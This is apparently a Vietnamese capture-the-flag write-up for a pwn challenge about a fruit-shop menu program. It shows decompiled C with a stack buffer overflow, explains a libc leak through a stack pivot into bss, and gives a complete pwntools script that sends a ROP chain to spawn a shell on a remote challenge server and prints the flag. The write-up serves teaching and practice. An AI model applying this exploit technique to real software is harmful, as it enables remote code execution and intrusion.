# Tiem hoa
## Source code
```c
int __fastcall main(int argc, const char **argv, const char **envp)
{
  int choice; // [rsp+Ch] [rbp-4h] BYREF

  setvbuf(stdin, 0, 2, 0);
  setvbuf(_bss_start, 0, 2, 0);
  receipt_callback = default_print_receipt;
  printf("%s", banner);
  while ( 1 )
  {
    while ( 1 )
    {
      while ( 1 )
      {
        while ( 1 )
        {
          while ( 1 )
          {
            printf(
              "\n"
              "=== SHOP HOA QUA CUA HNAIW ===\n"
              "1. Nhap ten khach hang\n"
              "2. Xem bang gia mau\n"
              "3. Dat hang\n"
              "4. In hoa don\n"
              "5. Thoat\n"
              "lua chon> ");
            if ( (unsigned int)__isoc99_scanf("%d", &choice) != 1 )
              return 0;
            if ( choice != 1 )
              break;
            printf("Ten khach hang> ");
            if ( (unsigned int)__isoc99_scanf(" %63[^\n]", customer_name) == 1 )
            {
              has_customer = 1;
              puts("Da luu ten khach hang.");
            }
          }
          if ( choice != 2 )
            break;
          show_price();
        }
        if ( choice != 3 )
          break;
        place_order();
      }
      if ( choice != 4 )
        break;
      print_receipt();
    }
    if ( choice == 5 )
      break;
    puts("Lua chon khong hop le.");
  }
  puts("Tam biet. Hen gap lai.");
  return 0;
}
void __cdecl show_price()
{
  puts("Gia mau: 25000 VND/1kg");
}
void __cdecl place_order()
{
  char note[64]; // [rsp+0h] [rbp-40h] BYREF

  if ( has_customer )
  {
    if ( ordered )
    {
      puts("Moi khach chi duoc dat mot don.");
    }
    else
    {
      ordered = 1;
      printf("Ghi chu don hang> ");
      getchar();
      read(0, note, 0x200u);
      puts("Da dat hang. Cam on quy khach.");
    }
  }
  else
  {
    puts("Hay nhap ten khach hang truoc.");
  }
}
void __cdecl print_receipt()
{
  if ( has_customer )
  {
    if ( ordered )
      receipt_callback();
    else
      puts("Hay dat hang truoc da.");
  }
  else
  {
    puts("Hay nhap ten khach hang truoc.");
  }
}
```
Code của bài khá là dễ đọc hiểu
## Bug
Ta thấy lỗi buffer overflow khá rõ ở hàm `place order`
## How to solve
Bài cho ta nhập 0x200 byte trong khi size của note chỉ là 64 vậy giờ ta có thể làm gì được với buffer overflow này đây.

<img width="703" height="86" alt="image" src="https://github.com/user-attachments/assets/000bd106-da51-4a78-9214-2afd1c64d6d8" />


Vì vẫn chưa leak được gì nên giờ có buffer overflow cũng không thể get shell được nên giờ ta phải tìm cách leak libc. Ta check các hàm in trong bài thì không có cái nào có thể giúp mình leak sẵn khi đã buffer overflow cả. 

<img width="714" height="103" alt="image" src="https://github.com/user-attachments/assets/b8eb99e1-48af-408b-adc1-3344d119cda5" />


Đọc code asm tại hàm printf thì ta thấy nếu ta có thể control được rax rồi cho chương trình nhảy vào lệnh mov rdi,rax để cho nó set up các thanh ghi và call printf là có thể leak được

<img width="2298" height="1525" alt="image" src="https://github.com/user-attachments/assets/7248fa05-5ae1-4484-abc7-16ba7a61a8cf" />


<img width="1686" height="1552" alt="image" src="https://github.com/user-attachments/assets/22a40532-2505-471c-9905-90fb18ad6049" />


Checkgadget của bài thì thấy có rất nhiều gadget nhưng có một gadget cực kì quan trọng

<img width="808" height="30" alt="image" src="https://github.com/user-attachments/assets/899a7a0e-c1c7-40c8-99f8-afac019d7de7" />


Gadget này cho phép ta control rax bằng rbp và ta có buffer overflow nên ta có thể control được rbp.Vậy bây giờ ta sẽ set up theo flow như trên để nó leak libc
- Đầu tiên phân tích gadget trên thì ta thấy nó mov rax, [rbp], nghĩa là rax sẽ bằng giá trị của rbp vậy thì overwrite saved rbp thành một ptr trỏ tới libc thì sau khi leave, ptr sẽ thành rbp còn libc thành [rbp] và sau khi thực hiện gadget thì rax = [rbp] = libc.
- Tuy nhiên printf sẽ coi rdi như một ptr và in giá trị bên trong nó ra nên sẽ không thể leak được libc. Ta phải set up overwrite saved rbp thành ptr trỏ tới ptr trỏ tới libc thì lúc này khi thực thi gadget thì rax = [rbp] = ptr trỏ tới libc và mov rdi, rax sẽ giúp ta leak được libc

Vậy giờ cần kiếm ptr trỏ tới ptr trỏ tới libc thì để chắc chắn thì mình sẽ nhập ptr đó vào bss bằng tên người dùng luôn

<img width="1597" height="44" alt="image" src="https://github.com/user-attachments/assets/f916548d-9c87-4a0c-9907-219ed1c8ee5c" />


Như này là chắc chắn sẽ leak được libc

<img width="1277" height="204" alt="image" src="https://github.com/user-attachments/assets/f8d91818-9f38-4553-9589-f9546fd05c75" />


Mình chọn ptr tại printf nằm phía trước read luôn, mục đích là để sau khi leak xong thì read để mình set up cho chương trình chạy tiếp chứ không chương trình mà dead thì dù có leak được cũng công cốc

<img width="956" height="416" alt="image" src="https://github.com/user-attachments/assets/ed29a61e-4ff4-41ec-a07e-478f41b1ed24" />


Vậy giờ leak xong thì mình read cái gì vào. Ta có stack frame lúc này đã được chuyển thành bss vậy thì ta cần phải set up saved rbp và saved rip cho nó. Mà sau khi leave thì rsp sẽ cực kì thấp nên ta không thể set up ropchain để getshell được

<img width="2559" height="743" alt="image" src="https://github.com/user-attachments/assets/e05d4542-699b-495a-a34c-ef16a96e4d80" />


Muốn rsp cao thì buộc phải set up cho nó leave ret thêm lần nữa để tránh lỗi khi call hàm. Sau đó mới cho nó nhảy vào read để ghi ropchain vào; tuy nhiên không phải muốn cho rsp cao là cho vì rsp phải có lệnh ở đấy cho nó chạy mà ta để ý thì buffer overflow cho ta nhập tận 0x200 byte dù không quá cao nhưng cũng đủ để không lỗi và ta set up sẵn để cho nó chạy tiếp vào hàm read ở đấy

<img width="2560" height="1285" alt="image" src="https://github.com/user-attachments/assets/3daf9d5c-4ffb-48d5-89cf-dc5169a1006d" />


Sau khi leave ret 2 lần thì rsp đã tạm ổn và rbp đã cao thì giờ cho nó chạy hàm read mình đã set up ở lần nhập trước

<img width="2503" height="763" alt="image" src="https://github.com/user-attachments/assets/a47263f9-c734-4a03-87cb-f790601c9db3" />


Sau khi rsp và rbp đã cao thì giờ chỉ cần nhập padding và ropchain vào là có thể getshell được rồi

<img width="1163" height="456" alt="image" src="https://github.com/user-attachments/assets/20cf24ea-26a1-4895-8509-ad29ac17909e" />


<img width="2558" height="1309" alt="image" src="https://github.com/user-attachments/assets/5ca0b02b-ef6c-45f5-9ab8-e147adeed29a" />


Lúc này dù rbp đã là giá trị không hợp lệ nhưng rsp cao là vẫn chạy được ropchain bình thường 

<img width="974" height="216" alt="image" src="https://github.com/user-attachments/assets/85d008b5-6de7-48ae-8a42-a7828a594fa4" />


## Solution
```c
#!/usr/bin/python3
from pwn import *

context.binary = exe = ELF('./chall_patched', checksec=False)
libc = ELF('./libc.so.6', checksec=False) 
context.terminal = ["cmd.exe", "/c", "start", "wt.exe", "wsl.exe", "bash", "-c"]

def GDB():
    if not args.REMOTE:
        gdb.attach(p, gdbscript = '''

        c
        ''')

s  = lambda data               : p.send(data)
sl = lambda data               : p.sendline(data)
sa = lambda msg, data          : p.sendafter(msg, data)
sla= lambda msg, data          : p.sendlineafter(msg, data)
r  = lambda nbytes=4096        : p.recv(nbytes)
ru = lambda msg, drop=True     : p.recvuntil(msg, drop=drop)
rl = lambda                    : p.recvline()
ia = lambda                    : p.interactive()

if args.REMOTE:
    p = remote('62.171.183.36', 30018)
else:
    p = process(exe.path)
# GDB()
# input()
###               Leak libc            ###
sla(b'lua chon> ',b'1')
sla(b'Ten khach hang> ',b'a'*0x20+p64(0x405020))
sla(b'lua chon> ',b'3')
sla(b'Ghi chu don hang> ',b'b'*64+p64(0x405080)+p64(0x0000000000401180)+p64(0x40124b))
input()
ru(b'Da dat hang. Cam on quy khach.')
r(1)

libc_leak=u64(r(6)+b'\0'*2)
print('libc leak:',hex(libc_leak))
libc.address=libc_leak-0x2055c0
print('libc base:',hex(libc.address))
###           Get shell            ###
poprdi=libc.address+0x000000000010f84b
binsh=next(libc.search(b'/bin/sh'))
system=libc.sym['system']
ret=0x00000000004013f8

s(b'a'*65+p64(0x405210)+p64(0x00000000004013f7)+b'z'*0x180+p64(0x405800)+p64(0x40125d))

input()

s(b'a'*72 +p64(poprdi)+p64(binsh)+p64(ret)+p64(system))

ia()
# KCSC{YOU_ARE_INSANE_WTFFFFFFFFFFFFFFFFFFFFFFFFFFFF}
```
## Kiến thức và bài học kinh nghiệm
2 bài tràn bộ đệm và bài này của a Đạt khá hay vì gần như bài chỉ cho mình mỗi cái bug còn lại mình phải tự xử lý tất cả từ việc tự leak rồi tự control chương trình sao cho nó không dead để getshell. Đòi hỏi mình phải tận dụng gadget của bài cũng như lệnh asm của bài để control chương trình theo ý mình và vì phải tự set up tất cả nên cần phải debug nhiều lần cùng với khả năng tính toán và tư duy rất nhiều.
